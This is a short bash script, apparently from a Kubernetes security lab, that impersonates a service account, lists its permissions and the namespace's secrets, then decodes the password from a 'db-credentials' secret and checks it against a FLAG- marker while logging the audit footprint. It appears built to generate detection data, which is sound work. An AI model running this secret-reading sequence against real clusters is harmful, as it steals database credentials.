#!/usr/bin/env bash
# S1 / variant A: enumerate permissions, list secrets, then read the target.
# Audit footprint: create selfsubjectrulesreviews, list secrets, get secrets/db-credentials.
SCENARIO="s1-rbac-secrets"; VARIANT="a"; NS="shop"; SA="web-sa"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
k auth can-i --list >/dev/null 2>&1 || true          # 1. discover own permissions
k get secrets >/dev/null 2>&1 || true                # 2. list secrets in namespace
PW=$(k get secret db-credentials -o jsonpath='{.data.password}' 2>/dev/null | base64 -d 2>/dev/null || true)
END=$(ts)

[[ "$PW" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$PW'"
record_run "$G"
